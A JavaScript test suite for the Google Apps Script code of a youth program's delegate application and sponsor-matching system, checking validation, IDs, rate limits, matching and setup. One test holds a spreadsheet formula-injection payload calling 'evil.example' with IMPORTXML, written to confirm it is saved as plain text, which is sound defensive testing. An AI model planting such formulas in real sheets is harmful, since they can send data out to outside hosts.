// Tests the Google Apps Script code (apps-script/*.gs) on this computer.
// Run with: npm test
//
// Apps Script only runs on Google's servers, so these tests load the .gs
// files with small stand-ins for Google's services: an in-memory Sheet,
// email, cache, and locks. They cover the logic (checking answers, IDs,
// saving rows, matching, assignments, Post suggestions, and setup). The
// real Sheet and real email are covered by TESTING.md.

import assert from "node:assert/strict";
import { loadSiteDetails } from "../lib/site-details.js";
import { colLetter, makeServices, loadScript } from "./lib/apps-script-sandbox.js";

// ---------------------------------------------------------------------------
// Test helpers
// ---------------------------------------------------------------------------

const { data: site } = loadSiteDetails();
const baseConfig = site.forms_config;
let passed = 0;
const failures = [];
function test(name, fn) {
	try { fn(); passed++; } catch (err) { failures.push(`${name}\n    ${err.message}`); }
}

function freshScript(overrides = {}) {
	const config = structuredClone(baseConfig);
	config.application.open = true;
	config.application.deadline_iso = "";
	Object.assign(config.application, overrides.application || {});
	const services = makeServices({ current: config });
	const g = loadScript(services);
	return { g, services, config };
}

// A complete, valid application built from the real questions.
function goodApplication(config, extra = {}) {
	const answers = {};
	for (const q of config.application.questions) {
		answers[q.id] = {
			text: "Sample", email: "student@example.com", phone: "(208) 555-0123", date: "2009-04-15", zip: "83702",
			number: String(config.year + 1), county: "Ada", select: q.options?.[0] ?? "", textarea: "Because.", checkbox: "yes",
		}[q.type];
	}
	answers.first_name = "Sam";
	answers.last_name = "Lee";
	answers.parent_email = "parent@example.com";
	answers.high_school = "Boise High School";
	return { form: "application", _format: "json", elapsed_ms: 60000, hp: "", ...answers, ...extra };
}

function post(g, payload) {
	const body = JSON.stringify(payload);
	const out = g.doPost({ postData: { contents: body, type: "text/plain", length: body.length } });
	return out.text ? JSON.parse(out.text) : out;
}

// Rows of a tab as plain objects ([] if the tab doesn't exist yet). Copied
// out of the script's sandbox so Node's comparisons work on them.
function rowsOf(g, tabName) {
	const sheet = g.getSpreadsheet_().getSheetByName(tabName);
	if (!sheet) return [];
	return Array.from(g.readRecords_(sheet).records, (r) => ({ ...r }));
}
const isDate = (value) => Object.prototype.toString.call(value) === "[object Date]";

// ---------------------------------------------------------------------------
// Delegate application
// ---------------------------------------------------------------------------

test("a valid application is saved with the next Applicant ID and emails go out", () => {
	const { g, services, config } = freshScript();
	const first = post(g, goodApplication(config, { submission_id: "aaaaaaaa-1111" }));
	assert.equal(first.ok, true, JSON.stringify(first));
	assert.equal(first.id, `${config.application.id_prefix}0001`);
	assert.match(first.message, /Sam/);
	const second = post(g, goodApplication(config, { submission_id: "bbbbbbbb-2222", email: "other@example.com" }));
	assert.equal(second.id, `${config.application.id_prefix}0002`);

	const rows = rowsOf(g, "Applications");
	assert.equal(rows.length, 2);
	assert.equal(rows[0].status, "Applied");
	assert.equal(rows[0].funding_source, "Pending");
	assert.equal(rows[0].county, "Ada");
	assert.equal(rows[0].phone, "208-555-0123");
	assert.ok(isDate(rows[0].birth_date), "birth date is stored as a real date");
	assert.ok(isDate(rows[0].submitted));
	assert.equal(services.sent.length, 2);
	assert.equal(services.sent[0].to, "student@example.com");
	assert.equal(services.sent[0].cc, "parent@example.com");
	assert.match(services.sent[0].subject, new RegExp(first.id));
	assert.doesNotMatch(services.sent[0].body, /\{first_name\}|\{applicant_id\}/);
});

test("retrying the same submission returns the same ID without a second row", () => {
	const { g, config } = freshScript();
	const payload = goodApplication(config, { submission_id: "retry-123456" });
	const a = post(g, payload);
	const b = post(g, payload);
	assert.equal(a.id, b.id);
	assert.equal(rowsOf(g, "Applications").length, 1);
});

test("answers are checked on the server too", () => {
	const { g, config } = freshScript();
	const bad = goodApplication(config, { first_name: "", email: "not-an-email", zip: "837", county: "Atlantis", parent_reviewed: "", birth_date: "2009-02-30" });
	const res = post(g, bad);
	assert.equal(res.ok, false);
	for (const id of ["first_name", "email", "zip", "county", "parent_reviewed", "birth_date"]) {
		assert.ok(res.errors[id], `expected an error for ${id}`);
	}
	assert.equal(rowsOf(g, "Applications").length, 0);
});

test("formula-looking answers are saved as plain text", () => {
	const { g, config } = freshScript();
	post(g, goodApplication(config, { why_attend: '=IMPORTXML("http://evil.example","//a")' }));
	const sheet = g.getSpreadsheet_().getSheetByName("Applications");
	const map = g.columnMap_(sheet);
	assert.equal(sheet.get(2, map.why_attend).charAt(0), "'");
});

test("the hidden spam box and too-fast submissions are quietly dropped", () => {
	const { g, config } = freshScript();
	assert.equal(post(g, goodApplication(config, { hp: "http://spam.example" })).ok, true);
	assert.equal(post(g, goodApplication(config, { elapsed_ms: 400 })).ok, true);
	assert.equal(rowsOf(g, "Applications").length, 0);
});

test("a closed application, or one past its deadline, is refused", () => {
	const closed = freshScript({ application: { open: false } });
	assert.equal(post(closed.g, goodApplication(closed.config)).ok, false);
	const late = freshScript({ application: { deadline_iso: "2020-04-15T23:59:59-06:00" } });
	const res = post(late.g, goodApplication(late.config));
	assert.equal(res.ok, false);
	assert.equal(res.message, late.config.application.closed_message);
});

test("more than 3 submissions from one email in an hour are refused", () => {
	const { g, config } = freshScript();
	const results = [1, 2, 3, 4].map((n) => post(g, goodApplication(config, { submission_id: `rate-limit-${n}000` })));
	assert.deepEqual(results.map((r) => r.ok), [true, true, true, false]);
});

test("a visitor without JavaScript gets a page back", () => {
	const { g, config } = freshScript();
	const params = {};
	for (const [k, v] of Object.entries(goodApplication(config, { _format: "html" }))) params[k] = [String(v)];
	const out = g.doPost({ parameters: params, postData: { contents: "x=y", type: "application/x-www-form-urlencoded", length: 3 } });
	assert.match(out.html, /Thank you!/);
	assert.match(out.html, /GBS\d\d-0001/);
});

// ---------------------------------------------------------------------------
// Sponsor inquiry
// ---------------------------------------------------------------------------

test("a sponsor inquiry is saved and staff are emailed, with replies going to the sponsor", () => {
	const { g, services, config } = freshScript();
	const res = post(g, {
		form: "sponsor_inquiry", _format: "json", elapsed_ms: 20000, hp: "", submission_id: "inquiry-0001",
		name: "Pat Jones", company: "Acme Co", email: "pat@acme.example", phone: "", city: "Boise",
		level: config.sponsor_inquiry.questions.find((q) => q.id === "level").options[0], message: "Hello",
	});
	assert.equal(res.ok, true, JSON.stringify(res));
	const rows = rowsOf(g, "Sponsor inquiries");
	assert.equal(rows.length, 1);
	assert.equal(rows[0].status, "New");
	assert.equal(services.sent[0].to, config.staff_email);
	assert.equal(services.sent[0].replyTo, "pat@acme.example");
	assert.match(services.sent[0].body, /Acme Co/);
});

// ---------------------------------------------------------------------------
// Setup and the Dashboard
// ---------------------------------------------------------------------------

test("setup builds every tab in order, with labeled columns and Dashboard formulas", () => {
	const { g, services } = freshScript();
	g.setup();
	const names = services.ss.getSheets().map((s) => s.name);
	assert.deepEqual(names, ["Dashboard", "Applications", "Sponsorships", "Match suggestions", "Sponsor inquiries", "Posts"]);
	const apps = services.ss.getSheetByName("Applications");
	const map = g.columnMap_(apps);
	for (const key of ["applicant_id", "submitted", "first_name", "county", "status", "assigned_post", "funding_source", "sponsorship_id", "notes"]) {
		assert.ok(map[key], `Applications should have a "${key}" column`);
	}
	assert.equal(apps.get(1, map.applicant_id), "Applicant ID");
	const statusLetter = colLetter(map.status);
	const dash = services.ss.getSheetByName("Dashboard");
	assert.equal(dash.get(5, 2), `=COUNTIF('Applications'!${statusLetter}2:${statusLetter},A5)`);
	assert.equal(dash.get(5, 4), "Ada");
	// Running setup again changes nothing about the columns.
	g.setup();
	assert.deepEqual(g.columnMap_(apps), map);
});

// ---------------------------------------------------------------------------
// Matching sponsors, assigning, and Post suggestions
// ---------------------------------------------------------------------------

function seededSheet() {
	const ctx = freshScript();
	const { g, services } = ctx;
	g.setup();
	const apps = services.ss.getSheetByName("Applications");
	const sponsors = services.ss.getSheetByName("Sponsorships");
	const am = g.columnMap_(apps);
	const sm = g.columnMap_(sponsors);
	const addApp = (row, id, school, county, status = "Post interview complete", funding = "Pending", day = row) => {
		apps.set(row, am.applicant_id, id); apps.set(row, am.first_name, `First${row}`); apps.set(row, am.last_name, "Test");
		apps.set(row, am.high_school, school); apps.set(row, am.county, county); apps.set(row, am.status, status);
		apps.set(row, am.funding_source, funding); apps.set(row, am.submitted, new Date(2027, 0, day));
	};
	addApp(2, "GBS27-0001", "Boise High School", "Ada");
	addApp(3, "GBS27-0002", "Borah High", "Ada");
	addApp(4, "GBS27-0003", "Twin Falls HS", "Twin Falls");
	addApp(5, "GBS27-0004", "Rigby High", "Jefferson");
	addApp(6, "GBS27-0005", "Meridian High", "Ada", "Accepted"); // not interviewed yet: skipped
	const addSponsor = (row, name, amount, type, value, day) => {
		sponsors.set(row, sm.sponsor_name, name); sponsors.set(row, sm.amount, amount);
		sponsors.set(row, sm.designation_type, type); sponsors.set(row, sm.designation_value, value);
		sponsors.set(row, sm.date, new Date(2027, 1, day));
	};
	addSponsor(2, "Ada County Rotary", 1000, "A specific county", "Ada County", 1); // 2 delegates
	addSponsor(3, "Boise High Alumni", 500, "A specific high school", "Boise High", 2);
	addSponsor(4, "Anonymous", "$500.00", "Wherever it's needed most", "", 3);
	return { ...ctx, apps, sponsors, am, sm };
}

test("suggestions prefer the same high school, then county, then anywhere", () => {
	const { g, services } = seededSheet();
	g.suggestSponsorMatches();
	const rows = rowsOf(g, "Match suggestions");
	const by = Object.fromEntries(rows.map((r) => [r.applicant_id, r]));
	assert.equal(rows.length, 4, "only interviewed, pending applicants are considered");
	assert.equal(by["GBS27-0001"].match_type, "Same high school");
	assert.equal(by["GBS27-0001"].sponsor_name, "Boise High Alumni");
	assert.equal(by["GBS27-0002"].match_type, "Same county");
	assert.equal(by["GBS27-0003"].match_type, "Wherever needed most");
	assert.equal(by["GBS27-0004"].match_type, "No sponsorship available yet");
	// Missing details were filled in on the Sponsorships tab.
	const sponsorships = rowsOf(g, "Sponsorships");
	assert.deepEqual(sponsorships.map((s) => s.sponsorship_id), ["SP27-001", "SP27-002", "SP27-003"]);
	assert.equal(sponsorships[0].delegates, 2);
	assert.equal(sponsorships[0].designation_type, "County");
	assert.equal(sponsorships[2].designation_type, "Anywhere");
	assert.ok(services.alerts.some((a) => /3 suggested matches/.test(a)));
});

test("assigning a selected match updates the applicant and the sponsorship", () => {
	const { g, services, apps, sponsors, am, sm } = seededSheet();
	g.suggestSponsorMatches();
	const matches = services.ss.getSheetByName("Match suggestions");
	matches.activate();
	matches.activeRange = matches.getRange(2, 1, 3, 9); // three suggestion rows
	g.assignSelectedMatch();
	assert.equal(apps.get(2, am.status), "Funded");
	assert.equal(apps.get(2, am.funding_source), "Sponsor");
	assert.equal(apps.get(2, am.sponsorship_id), "SP27-002");
	assert.equal(sponsors.get(3, sm.status), "Assigned");
	assert.equal(sponsors.get(2, sm.assigned_applicants), "GBS27-0002");
	assert.equal(sponsors.get(2, sm.status), "Unassigned", "a 2-delegate sponsorship with 1 used stays open");
	const results = rowsOf(g, "Match suggestions").map((r) => r.result);
	assert.ok(results.slice(0, 3).every((r) => /^Assigned/.test(r)), results.join(" / "));
	// A second assignment against a now-full sponsorship is refused.
	const outcome = g.applyAssignments_([{ applicant_id: "GBS27-0004", sponsorship_id: "SP27-002", row: 9 }],
		g.indexBy_(rowsOf(g, "Applications"), "applicant_id"), g.indexBy_(rowsOf(g, "Sponsorships"), "sponsorship_id"));
	assert.equal(outcome[0].ok, false);
});

test("Post suggestions use the preferred Post, or the only Post in the county", () => {
	const { g, services, apps, am } = seededSheet();
	const posts = services.ss.getSheetByName("Posts");
	const pm = g.columnMap_(posts);
	[["2", "Boise", "Ada"], ["21", "Meridian", "Ada"], ["7", "Twin Falls", "Twin Falls"]].forEach(([n, town, county], i) => {
		posts.set(i + 2, pm.post_number, n); posts.set(i + 2, pm.town, town); posts.set(i + 2, pm.county, county);
	});
	apps.set(3, am.preferred_post, "Post 21 Meridian");
	g.suggestPostByCounty();
	assert.equal(apps.get(2, am.assigned_post), "", "Ada has two Posts and no preference: left for staff");
	assert.match(apps.getRange(2, am.assigned_post).getNote(), /Post 2 \(Boise\); Post 21 \(Meridian\)/);
	assert.equal(apps.get(3, am.assigned_post), "21");
	assert.equal(apps.get(4, am.assigned_post), "7");
	assert.match(apps.getRange(5, am.assigned_post).getNote(), /No Posts are listed for Jefferson County/);
});

// ---------------------------------------------------------------------------
// Small helpers
// ---------------------------------------------------------------------------

test("helper functions", () => {
	const { g } = freshScript();
	assert.equal(g.normalizeSchool_("Boise High School"), g.normalizeSchool_("boise hs"));
	assert.equal(g.normalizeSchool_("The Borah Senior High"), "borah");
	assert.notEqual(g.normalizeSchool_("Boise High"), g.normalizeSchool_("Borah High"));
	assert.equal(g.normalizeCounty_("Twin Falls County"), "twin falls");
	assert.equal(g.classifyDesignation_("Wherever it's needed most"), "Anywhere");
	assert.equal(g.classifyDesignation_("A specific high school"), "High school");
	assert.equal(g.classifyDesignation_("Boise"), null);
	assert.equal(g.nextApplicantId_(["GBS27-0009", "GBS26-0400", "", "GBS27-0002"], "GBS27-"), "GBS27-0010");
	assert.equal(g.escapeForSheet_("+1 208 555 0123"), "'+1 208 555 0123");
	assert.equal(g.escapeForSheet_("Hello"), "Hello");
	assert.equal(g.fillTemplate_("Hi {first_name}, {unknown}", { first_name: "Sam" }), "Hi Sam, {unknown}");
	assert.equal(g.columnLetter_(28), "AB");
	assert.equal(g.remainingCapacity_({ delegates: 3, assigned_applicants: "GBS27-0001, GBS27-0002" }), 1);
});

console.log(`Apps Script tests: ${passed} passed, ${failures.length} failed.`);
if (failures.length) {
	console.log(`\n${failures.map((f) => `✗ ${f}`).join("\n\n")}`);
	process.exit(1);
}
